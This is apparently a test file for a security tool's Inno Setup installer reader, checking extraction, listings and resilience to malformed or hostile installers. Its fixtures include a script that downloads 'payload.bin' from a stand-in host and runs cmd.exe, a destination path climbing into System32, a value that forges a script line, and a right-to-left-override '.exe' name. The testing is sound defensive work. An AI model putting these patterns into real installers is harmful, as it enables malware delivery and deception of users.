'use strict';
// ════════════════════════════════════════════════════════════════════════════
// inno-installer.test.js — an Inno Setup installer read as its loader and
// its Setup program read it (src/renderers/inno-installer.js, run by
// src/exe-contents.js): the files its setup data names, the Setup program,
// the DLLs Setup loads, the listing of its setup data and Pascal script.
// Installers are built byte by byte in every release's layout
// (tests/helpers/inno-builder.js, from src/renderers/inno-layouts.js);
// the real installers of the measure, compared with innoextract, are what
// holds the layouts to Inno Setup's own reading. Then what a hostile
// installer can do to the reader, by a generator: the payload cut at every
// structure, counts and sizes that lie, entries that point outside their
// tables, chunks that end early, go on or are shared by thousands of
// files, names that climb out of {app}, ids that lie, a Pascal script whose
// tables refer to themselves, clocks and budgets that run out, values that
// would forge a line of the listing.
// ════════════════════════════════════════════════════════════════════════════

const test = require('node:test');
const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const { loadModules } = require('../helpers/load-bundle.js');
const B = require('../helpers/inno-builder.js');

const FILES = [
  'src/constants.js', 'src/hashes.js', 'src/mitre.js', 'src/trusted-cas.js', 'src/binary-reader.js',
  'src/renderer-helpers.js', 'src/binary-class.js', 'src/capabilities.js', 'src/binary-overlay.js',
  'src/binary-strings.js', 'src/binary-exports.js', 'src/renderers/x509-renderer.js', 'src/util/bytes.js',
  'src/archive-budget.js', 'src/inner-files.js', 'src/archive-analysis.js', 'src/file-format.js', 'src/renderer-registry.js',
  'src/renderers/go-binary.js', 'vendor/pako.min.js', 'src/decompressor.js', 'src/util/cipher.js',
  'src/codecs/codec-budget.js', 'src/codecs/lzma.js', 'src/codecs/filters.js', 'src/codecs/xz.js', 'src/codecs/bzip2.js',
  'src/codecs/inflate.js', 'src/renderers/inno-layouts.js', 'src/renderers/inno-installer.js', 'src/exe-wrappers.js', 'src/exe-contents.js',
  'src/renderers/pe-renderer.js', 'src/report-facts.js',
];
const ctx = loadModules(FILES, { expose: ['PeRenderer', 'InnoInstaller', 'ReportFacts', 'PARSER_LIMITS', 'ArchiveBudget', 'CodecBudget', 'InnerFiles', 'INNO_LAYOUTS'] });
const { InnoInstaller, ReportFacts, INNO_LAYOUTS: L } = ctx;

const ab = (b) => b.buffer.slice(b.byteOffset, b.byteOffset + b.byteLength);
const sha = (b) => crypto.createHash('sha256').update(b).digest('hex');

async function withLimits(over, fn) {
  const old = InnoInstaller.limits;
  InnoInstaller.limits = () => Object.assign({}, ctx.PARSER_LIMITS, over);
  try { return await fn(); } finally { InnoInstaller.limits = old; }
}
async function analyse(bytes, budgets) {
  ctx.window.app = Object.assign({ _archiveBudget: new ctx.ArchiveBudget(), _decodeBudget: new ctx.CodecBudget() }, budgets || {});
  try { return await new ctx.PeRenderer().analyzeForSecurity(ab(bytes), 'setup.exe'); } finally { delete ctx.window.app; }
}
const wrapper = (f) => ((f.exeInfo && f.exeInfo.wrappers) || []).find(w => w.kind === 'inno') || null;
const inno = (f) => (f._innerFiles || []).filter(e => e.source === 'inno');
const rows = (f, sev) => (f.incomplete || []).filter(x => !sev || x.severity === sev);
async function readAll(list) {
  const out = [];
  for (const e of list) {
    try { out.push({ path: e.path, bytes: Buffer.from(await e.read()) }); } catch (err) { out.push({ path: e.path, error: err.message, why: err.innerWhy }); }
  }
  return out;
}

// ── A small installer in a release's layout ───────────────────────────────
const RANGE = (n, seed) => { const b = Buffer.alloc(n); let x = seed || 7; for (let i = 0; i < n; i++) { x = (x * 1103515245 + 12345) >>> 0; b[i] = x >>> 24; } return b; };
// Bytes with E8 calls in them, as a program has (the call filter changes
// them).
const CALLS = (() => { const b = RANGE(70000, 3); for (let i = 0; i < b.length - 5; i += 37) { b[i] = 0xE8; b[i + 4] = i % 2 ? 0x00 : 0xFF; } return b; })();

function ids() { return Object.keys(L.ids); }
function lay(id, k) { return B.layout(L, id, k); }

// What each layout calls a field: the file location's checksum.
function spec(id, o) {
  const opts = o || {};
  const l = lay(id, opts.layoutIndex);
  const fileA = Buffer.from('first file, in a zlib chunk with another\r\n'.repeat(20));
  const fileB = CALLS;
  const fileC = Buffer.from('stored on its own');
  const chunk1 = Buffer.concat([fileA, B.encodeCalls(fileB, 65536)]);
  const locSum = (b) => (l.rec('FileLocationEntry').f.has('SHA256Sum') ? B.sha(b) : B.sha1(b));
  const code = B.ifps({
    types: [{ t: 28 }, { t: 6 }],
    procs: [
      { ext: true, name: '', decl: Buffer.from('dll:urlmon.dll\0URLDownloadToFileW\0\x03\x01\x00', 'latin1') },
      { ext: true, name: 'EXEC' },
      { code: Buffer.concat([B.op.push(B.op.ustr(0, 'https://example.invalid/payload.bin')), B.op.call(0), B.op.push(B.op.ustr(0, 'cmd.exe')), B.op.call(1), B.op.ret()]), name: 'INITIALIZESETUP', decl: '0 0' },
    ],
  });
  return Object.assign({
    id,
    layoutIndex: opts.layoutIndex,
    header: { strings: { AppName: 'Loupe test', AppVersion: '1.0', DefaultDirName: '{autopf}\\Loupe test', AppPublisher: 'Example' }, fields: { CompressMethod: 'cmZip' } },
    entries: {
      languages: [{ s: { Name: 'english', LanguageName: 'English' }, f: { LanguageID: 0x409 } }],
      files: [
        { s: { SourceFilename: 'a.txt', DestName: '{app}\\a.txt' }, f: { LocationEntry: 0 } },
        { s: { SourceFilename: 'b.exe', DestName: '{app}\\bin\\b.exe' }, f: { LocationEntry: 1 } },
        { s: { SourceFilename: 'c.dat', DestName: '{tmp}\\c.dat' }, f: { LocationEntry: 2, Options: ['foDeleteAfterInstall'] } },
        { s: { DestName: '{app}\\unins000.exe' }, f: { LocationEntry: 0xFFFFFFFF, FileType: 'ftUninstExe' } },
      ],
      run: [{ s: { Name: '{tmp}\\c.dat', Parameters: '/quiet "x"', Check: 'IsAdmin' }, f: { ShowCmd: 0, Options: ['roShellExec'] } }],
      registry: [{ s: { Subkey: 'Software\\Example', ValueName: 'Path', ValueData: '{app}' }, f: { RootKey: 0x80000001, Typ: 'rtString' } }],
    },
    chunks: [{ method: 'zlib', data: chunk1 }, { method: 'stored', data: fileC }],
    locations: [
      { chunk: 0, sub: 0, size: fileA.length, flags: ['ChunkCompressed'], sha: locSum(fileA) },
      { chunk: 0, sub: fileA.length, size: fileB.length, flags: ['ChunkCompressed', 'CallInstructionOptimized'], sha: locSum(fileB) },
      { chunk: 1, sub: 0, size: fileC.length, flags: [], sha: locSum(fileC) },
    ],
    code,
    files: { a: fileA, b: fileB, c: fileC },
  }, opts.over || {});
}

test('every layout: the files under their destinations, byte for byte; the Setup program; the listing; the facts', async () => {
  for (const id of ids()) {
    for (let k = 0; k < L.ids[id].length; k++) {
      const s = spec(id, { layoutIndex: k });
      // An ambiguous id is read as the release its Setup program names.
      const rel = L.ids[id][k].releases[0];
      const program = Buffer.concat([Buffer.from('MZ'), Buffer.from('\0\0Inno Setup version ' + rel + ' (u)\0', L.ids[id][k].unicode ? 'utf16le' : 'latin1')]);
      const built = B.build(L, Object.assign({ program }, s));
      const f = await analyse(built.bytes);
      const w = wrapper(f);
      const label = id + ' / ' + rel;
      assert.ok(w, label);
      assert.equal(w.unpacked, 'yes', label + ': ' + w.why);
      const i = f.exeInfo.inno;
      assert.equal(i.id, id, label);
      assert.ok(i.releases.includes(rel), label + ': ' + i.layout);
      assert.equal(i.guess, null, label);
      assert.deepEqual(rows(f, 'medium').map(x => x.what), [], label);
      const m = inno(f);
      const paths = Array.from(m, e => e.path);
      assert.deepEqual(paths, ['[Inno Setup script].iss', '[Inno Setup program].exe', '{tmp}/_isetup/_iszlib.dll', '{app}/a.txt', '{app}/bin/b.exe', '{tmp}/c.dat'], label);
      const got = await readAll(m);
      assert.equal(sha(got[3].bytes), sha(s.files.a), label);
      assert.equal(sha(got[4].bytes), sha(s.files.b), label + ': the call filter undone');
      assert.equal(sha(got[5].bytes), sha(s.files.c), label);
      assert.equal(sha(got[1].bytes), sha(program), label + ': the Setup program');
      assert.equal(got[2].bytes.toString('latin1'), 'MZ decompressor DLL (test)', label + ': the DLL Setup loads');
      const text = got[0].bytes.toString('utf8');
      assert.match(text, /\[Run\]\nName: "\{tmp\}\\c\.dat"; Parameters: "\/quiet ""x"""; ShowCmd: hidden; Flags: shellexec; Check: "IsAdmin"/, label);
      assert.match(text, /\[Registry\]\nRoot: HKCU; Subkey: "Software\\Example"; ValueName: "Path"; ValueData: "\{app\}"; ValueType: string/, label);
      assert.match(text, /external "URLDownloadToFileW@urlmon\.dll" stdcall delayload;/, label);
      assert.match(text, /function "INITIALIZESETUP" \(exported\)[^\n]*\n {2}"https:\/\/example\.invalid\/payload\.bin"\n {2}call external "URLDownloadToFileW@urlmon\.dll"\n {2}"cmd\.exe"\n {2}call external "EXEC"/, label);
      assert.equal(m[0].scriptKind, 'iss');
      // No reading of the chunks' ends said anything.
      assert.deepEqual(rows(f, 'medium'), [], label);
      // The facts.
      const facts = ReportFacts.collect(f).groups;
      const g = facts.find(x => x.key === 'inno');
      assert.ok(g, label);
      assert.ok(facts.find(x => x.key === 'inno.run'), label);
      assert.deepEqual(Array.from(facts.find(x => x.key === 'inno.imports').rows[0]), ['URLDownloadToFileW', 'urlmon.dll'], label);
      assert.ok(facts.find(x => x.key === 'inno.strings').items.includes('https://example.invalid/payload.bin'), label);
    }
  }
});

// ── Hostile installers, by a generator ────────────────────────────────────
const ID7 = 'Inno Setup Setup Data (6.7.0)';
const ID6 = 'Inno Setup Setup Data (6.1.0) (u)';
const ID5A = 'Inno Setup Setup Data (5.5.7)';

// Every cut of the payload at a structure's edge (and a byte to each
// side): the reader stops with a reason, never throws, never lists a file
// it cannot place, and every file it lists reads to its own bytes or
// stops with a reason.
test('a payload cut at every structure stops with reasons', async () => {
  for (const id of [ID7, ID6, ID5A]) {
    const s = spec(id);
    const built = B.build(L, s);
    const at = built.overlayAt;
    const edges = new Set();
    const mark = (p) => { for (const d of [-1, 0, 1, 5, 9, 13]) if (p + d > at && p + d < built.bytes.length) edges.add(p + d); };
    mark(at);
    for (const c of built.chunkAt) { mark(at + c.start); mark(at + c.start + 4); mark(at + c.start + 4 + c.csize); }
    mark(built.off0); mark(built.off0 + 64); mark(built.off0 + 64 + 53); mark(built.offExe);
    for (let p = built.off0; p < built.offExe; p += 97) edges.add(p);
    for (const cut of [...edges].sort((a, b) => a - b)) {
      const bytes = built.bytes.subarray(0, cut);
      let f;
      try { f = await analyse(bytes); } catch (e) { assert.fail(id + ' cut at ' + cut + ': ' + e.message); }
      const w = wrapper(f);
      if (!w) continue;   // the loader's table no longer lands in the file
      const i = f.exeInfo.inno;
      const label = id + ' cut at ' + cut;
      if (!i || !i.releases) {
        assert.ok(rows(f).length > 0, label + ': a stop says why');
        assert.equal(inno(f).length, 0, label);
        continue;
      }
      const got = await readAll(inno(f));
      for (const g of got) {
        if (g.error) { assert.ok(g.why, label + ': ' + g.path + ' stops with a reason'); continue; }
        if (g.path === '{app}/a.txt') assert.equal(sha(g.bytes), sha(s.files.a), label);
        if (g.path === '{tmp}/c.dat') assert.equal(sha(g.bytes), sha(s.files.c), label);
      }
    }
  }
});

test('counts that lie stop before their loop, with a reason', async () => {
  for (const [field, n] of [['NumFileEntries', 0x7FFFFFFF], ['NumRunEntries', 50000000], ['NumLanguageEntries', 0xFFFFFFFF], ['NumFileLocationEntries', 0x10000000]]) {
    const s = spec(ID7);
    s.header.fields[field] = n;
    const t0 = Date.now();
    const f = await analyse(B.build(L, s).bytes);
    assert.ok(Date.now() - t0 < 3000, field);
    const med = rows(f, 'medium').map(x => x.what + ' ' + x.why).join(' | ');
    assert.match(med, /setup data did not read|file locations did not read/, field + ': ' + med);
    assert.ok(!inno(f).some(e => /^\{app\}/.test(e.path)), field + ': no file listed from a layout that did not read');
  }
});

test('entries that point outside their tables, chunks that end early or go on', async () => {
  // A location past the table.
  let s = spec(ID7);
  s.entries.files[0].f.LocationEntry = 99;
  let f = await analyse(B.build(L, s).bytes);
  assert.match(rows(f, 'medium').map(x => x.what).join('|'), /name locations it does not have/);
  assert.ok(!inno(f).some(e => e.path === '{app}/a.txt'));
  // A chunk that declares more than the file holds.
  s = spec(ID7);
  s.locations.forEach(l => { if (l.chunk === 0) l.fields = { ChunkCompressedSize: 0x7FFFFFFF }; });
  f = await analyse(B.build(L, s).bytes);
  let got = await readAll(inno(f));
  assert.ok(got.find(g => g.path === '{app}/a.txt').error);
  // A file whose size runs past its chunk's stream.
  s = spec(ID7);
  s.locations[0].size = s.files.a.length + s.files.b.length + 10;
  s.locations[0].sha = null;
  f = await analyse(B.build(L, s).bytes);
  got = await readAll(inno(f));
  const a = got.find(g => g.path === '{app}/a.txt');
  assert.ok(a.error || a.bytes.length < s.locations[0].size);
  assert.match(rows(f, 'medium').map(x => x.what).join('|'), /cut short|did not unpack/);
  // A chunk whose stream holds bytes past its last file.
  s = spec(ID7);
  s.chunks[1] = { method: 'stored', data: Buffer.concat([s.files.c, Buffer.from('hidden tail')]) };
  f = await analyse(B.build(L, s).bytes);
  await readAll(inno(f));
  assert.match(rows(f, 'medium').map(x => x.what + ' ' + x.why).join('|'), /bytes no file it names is read from.*11 bytes of decoded data past its last file/);
  // A checksum that does not hold.
  s = spec(ID7);
  s.locations[2].sha = Buffer.alloc(32, 1);
  f = await analyse(B.build(L, s).bytes);
  await readAll(inno(f));
  assert.match(rows(f, 'medium').map(x => x.what).join('|'), /does not match the checksum/);
  // No 'zlb' magic where a chunk should start.
  s = spec(ID7);
  s.chunks[1].magic = Buffer.from('zlb!', 'latin1');
  f = await analyse(B.build(L, s).bytes);
  got = await readAll(inno(f));
  assert.equal(got.find(g => g.path === '{tmp}/c.dat').why, 'unreadable');
});

test('a chunk shared by thousands of files is decoded once, front to back', async () => {
  const n = 3000;
  const data = Buffer.alloc(n * 16);
  for (let i = 0; i < n; i++) data.write(String(i).padStart(16, '-'), i * 16, 'latin1');
  const s = spec(ID7);
  s.entries.files = [];
  s.locations = [];
  for (let i = 0; i < n; i++) {
    s.entries.files.push({ s: { DestName: '{app}\\f' + i + '.txt' }, f: { LocationEntry: i } });
    s.locations.push({ chunk: 0, sub: i * 16, size: 16, flags: ['ChunkCompressed'] });
  }
  s.chunks = [{ method: 'zlib', data }];
  const f = await analyse(B.build(L, s).bytes);
  const m = inno(f).filter(e => /^\{app\}\/f/.test(e.path));
  assert.equal(m.length, n);
  const t0 = Date.now();
  const got = await readAll(m);
  assert.ok(Date.now() - t0 < 10000);
  assert.equal(got[1234].bytes.toString('latin1'), '------------1234');
  assert.equal(f.exeInfo.inno.chunks, 1);
});

test('names that climb out of {app} are listed as their entry names them; values cannot forge a line', async () => {
  const s = spec(ID7);
  s.entries.files[0].s.DestName = '{app}\\..\\..\\..\\Windows\\System32\\evil.dll';
  s.entries.run[0].s.Name = 'calc.exe"\n[Run]\nName: "{tmp}\\fake.exe';
  s.entries.run[0].s.Parameters = '\u202Egnp.exe';
  const f = await analyse(B.build(L, s).bytes);
  assert.ok(inno(f).some(e => e.path === '{app}/../../../Windows/System32/evil.dll'));
  const text = (await readAll(inno(f).filter(e => e.innoScript)))[0].bytes.toString('utf8');
  assert.doesNotMatch(text, /\n\[Run\]\nName: "\{tmp\}\\fake\.exe/);
  assert.match(text, /calc\.exe""⟨U\+000A⟩\[Run\]⟨U\+000A⟩Name: ""\{tmp\}\\fake\.exe/);
  assert.match(text, /⟨U\+202E⟩gnp\.exe/);
  // The facts keep the value as the file has it.
  assert.equal(f.exeInfo.inno.entries.run.rows[0].Name, 'calc.exe"\n[Run]\nName: "{tmp}\\fake.exe');
});

test('ids that lie or that Loupe has no layout for name the installer and read nothing', async () => {
  for (const id of ['Inno Setup Setup Data (7.9.9)', 'Inno Setup Setup Data (5.1.0)', 'My Inno Setup Extensions Setup Data (3.0.6.1)', 'Inno Setup Setup Data (6.7.0) (u)']) {
    const s = spec(ID7);
    const built = B.build(L, s);
    const bytes = Buffer.from(built.bytes);
    bytes.fill(0, built.off0, built.off0 + 64);
    bytes.write(id, built.off0, 'latin1');
    const f = await analyse(bytes);
    const w = wrapper(f);
    if (!w) continue;   // the wrapper's own match refuses it
    assert.equal(inno(f).length, 0, id);
    assert.notEqual(w.unpacked, 'yes', id);
    assert.ok(rows(f).some(x => /setup data was not read/.test(x.what)), id);
  }
});

test('an id several releases write: the release its Setup program names, else a guess at medium', async () => {
  // 5.5.7 to 5.6.1 all write "(5.5.7)"; 5.6.0 counts its wizard images,
  // 5.5.7 to 5.5.9 do not, so with an image the layouts read differently.
  const image = [[Buffer.from('BM wizard image')]];
  for (const [k, rel] of [[0, '5.5.7'], [1, '5.5.9'], [2, '5.6.1']]) {
    const s = Object.assign(spec(ID5A, { layoutIndex: k }), { images: k === 2 ? [image[0], image[0]] : [[image[0][0]], [image[0][0]]] });
    const said = await analyse(B.build(L, Object.assign({}, s, { program: Buffer.from('MZ..Inno Setup version ' + rel + ' (a)\0', 'latin1') })).bytes);
    assert.ok(said.exeInfo.inno.releases.includes(rel), rel);
    assert.equal(said.exeInfo.inno.guess, null);
    assert.equal(rows(said, 'medium').length, 0, rel);
    assert.match(said.exeInfo.inno.layoutBy, /its Setup program says it is/);
    // A program that names no release: the first layout that reads to the
    // end, said as a guess.
    const silent = await analyse(B.build(L, Object.assign({}, s, { program: Buffer.from('MZ no version here') })).bytes);
    assert.ok(silent.exeInfo.inno.guess, rel);
    assert.ok(rows(silent, 'medium').some(x => /read by a guess/.test(x.what)), rel);
    assert.equal(inno(silent).filter(e => /^\{app\}/.test(e.path)).length, 2, rel);
  }
  // A program that names a release whose layout does not read the data:
  // read by the layout that does, said as a guess.
  const s = Object.assign(spec(ID5A, { layoutIndex: 2 }), { images: [image[0], image[0]] });
  const lie = await analyse(B.build(L, Object.assign({}, s, { program: Buffer.from('MZ..Inno Setup version 5.5.7 (a)\0', 'latin1') })).bytes);
  assert.ok(rows(lie, 'medium').some(x => /read by a guess/.test(x.what)));
  assert.match(lie.exeInfo.inno.guess, /its Setup program says 5\.5\.7, whose layout does not read its setup data to its end/);
  assert.ok(lie.exeInfo.inno.releases.includes('5.6.1'));
});

test('encrypted setup data or files are named, not read', async () => {
  let s = spec('Inno Setup Setup Data (6.5.2)');
  s.encryption = 'full';
  let f = await analyse(B.build(L, s).bytes);
  assert.equal(inno(f).length, 0);
  assert.ok(rows(f, 'info').some(x => /is encrypted/.test(x.what)));
  assert.equal(wrapper(f).unpacked, 'no');
  s = spec('Inno Setup Setup Data (6.5.2)');
  s.encryption = 'files';
  s.locations[2].flags = ['ChunkEncrypted'];
  f = await analyse(B.build(L, s).bytes);
  const c = inno(f).find(e => e.path === '{tmp}/c.dat');
  assert.ok(c && c.skip === 'encrypted');
  assert.equal(wrapper(f).unpacked, 'partly');
  // A broken encryption header's CRC: Setup stops there.
  s = spec('Inno Setup Setup Data (6.5.2)');
  s.badEncryptionCrc = true;
  f = await analyse(B.build(L, s).bytes);
  assert.ok(rows(f, 'medium').some(x => /setup data was not read/.test(x.what)));
});

test('damaged blocks, trailing data, odd string lengths', async () => {
  let s = spec(ID7);
  s.block1Opts = { badChunk: 0 };
  let f = await analyse(B.build(L, s).bytes);
  assert.ok(rows(f, 'medium').some(x => /CRC of its chunk/.test(x.why)));
  s = spec(ID7);
  s.block1Opts = { badHeader: true };
  f = await analyse(B.build(L, s).bytes);
  assert.ok(rows(f, 'medium').some(x => /header's CRC/.test(x.why)));
  s = spec(ID7);
  s.tail = Buffer.from('appended to the setup data');
  f = await analyse(B.build(L, s).bytes);
  assert.ok(rows(f, 'medium').some(x => /bytes after its last entry/.test(x.what)));
  s = spec(ID7);
  s.header.lens = { AppName: 3 };
  f = await analyse(B.build(L, s).bytes);
  assert.ok(rows(f, 'medium').some(x => /did not read/.test(x.what)));
});

test('the Pascal script: tables that refer outside or to themselves, unknown instructions, counts that lie', async () => {
  const run = (code) => InnoInstaller.ifps(code, { deadline: Date.now() + 2000 });
  // A record type of itself.
  let r = run(B.ifps({ types: [{ t: 11, extra: Buffer.concat([B.op.v(1).subarray(1), Buffer.from([0, 0, 0, 0])]) }] }));
  assert.equal(r.ok, false);
  assert.match(r.error, /unknown type|does not read/);
  // Counts past what the bytes hold.
  r = run(B.ifps({ nTypes: 0x7FFFFFFF }));
  assert.equal(r.ok, false);
  // A procedure whose code lies outside the script.
  r = run(B.ifps({ procs: [{ at: 0xFFFFFF00, len: 100, name: 'X', code: Buffer.alloc(0) }] }));
  assert.equal(r.ok, false);
  // An instruction it does not know: the function's listing stops there.
  r = run(B.ifps({ procs: [{ code: Buffer.concat([B.op.push(B.op.ustr(0, 'before')), Buffer.from([77, 1, 2, 3]), B.op.push(B.op.ustr(0, 'after'))]), name: 'F' }] }));
  assert.equal(r.ok, true);
  assert.deepEqual(Array.from(r.strings), ['before']);
  assert.match(r.procs[0].stopped, /instruction Loupe does not know/);
  // A string constant whose length runs past the code.
  r = run(B.ifps({ procs: [{ code: Buffer.concat([Buffer.from([2, 1, 0, 0, 0, 0, 0xFF, 0xFF, 0xFF, 0x7F])]), name: 'F' }] }));
  assert.equal(r.ok, true);
  assert.deepEqual(Array.from(r.strings), []);
  // A string as many times as fits: kept once, counted every time.
  const many = Buffer.concat(Array.from({ length: 5000 }, () => B.op.push(B.op.ustr(0, 'same'))));
  r = run(B.ifps({ procs: [{ code: many, name: 'F' }] }));
  assert.deepEqual(Array.from(r.strings), ['same']);
  assert.equal(r.nStrings, 5000);
  // Procedures past what is listed: a stop, before anything is kept.
  r = run(B.ifps({ nProcs: 100000, procs: [] }));
  assert.equal(r.ok, false);
  // Calls and strings past what the listing keeps: cut, counted, said.
  const tiny = Buffer.concat(Array.from({ length: 300000 }, () => B.op.call(0)));
  r = run(B.ifps({ procs: [{ ext: true, name: 'X' }, { code: tiny, name: 'F' }] }));
  assert.equal(r.ok, true);
  assert.equal(r.eventsCut, true);
  assert.equal(r.procs[1].events.length, 262144);
  // A clock already spent stops the walk, and says so.
  const big = Buffer.concat(Array.from({ length: 20000 }, (_, i) => B.op.push(B.op.ustr(0, 's' + i))));
  r = InnoInstaller.ifps(B.ifps({ procs: [{ code: big, name: 'F' }] }), { deadline: 1 });
  assert.equal(r.timed, true);
});

test('budgets and clocks stop the reader with a reason, at info', async () => {
  const s = spec(ID7);
  const built = B.build(L, s);
  // The setup data over its cap.
  let f = await withLimits({ INNO_SETUP_BYTES: 64 }, () => analyse(built.bytes));
  assert.ok(rows(f, 'info').some(x => /setup data was not read/.test(x.what)), JSON.stringify(rows(f)));
  assert.equal(inno(f).length, 0);
  // The load's decode budget spent: a compressed file stops with
  // 'budget', and the program says it was unpacked only in part.
  const db = new ctx.CodecBudget(0);
  f = await analyse(built.bytes, { _decodeBudget: db });
  const a = (await readAll(inno(f).filter(e => e.path === '{app}/a.txt')))[0];
  assert.equal(a.why, 'budget');
  assert.ok(rows(f, 'info').some(x => /unpacked only in part/.test(x.what)));
  // The archive budget spent: a file stops with 'limit'.
  const agg = new ctx.ArchiveBudget();
  f = await analyse(built.bytes, { _archiveBudget: agg });
  agg.decoded(agg.bytesLeft);
  const got = await readAll(inno(f).filter(e => e.path === '{app}/a.txt'));
  assert.equal(got[0].why, 'limit');
});

test('the listing as a file inside is cut at what the scan analyses of a text, at a line\'s end', async () => {
  const s = spec(ID7);
  s.entries.registry = Array.from({ length: 3000 }, (_, i) => ({ s: { Subkey: 'Software\\Example\\' + 'k'.repeat(1000) + i, ValueName: 'v', ValueData: 'd' }, f: { RootKey: 0x80000002, Typ: 'rtString' } }));
  const f = await withLimits({ INNER_TEXT_BYTES: 64 * 1024 }, () => analyse(B.build(L, s).bytes));
  const e = inno(f).find(x => x.innoScript);
  const b = Buffer.from(await e.read());
  assert.ok(b.length <= 64 * 1024);
  assert.match(b.toString('utf8'), /the script file stops here/);
  assert.equal(e.size, b.length);
  assert.ok(f.exeInfo.inno.scriptFile);
  assert.equal(f.exeInfo.inno.entries.registry.n, 3000);
  assert.equal(f.exeInfo.inno.entries.registry.rows.length, 500);
});
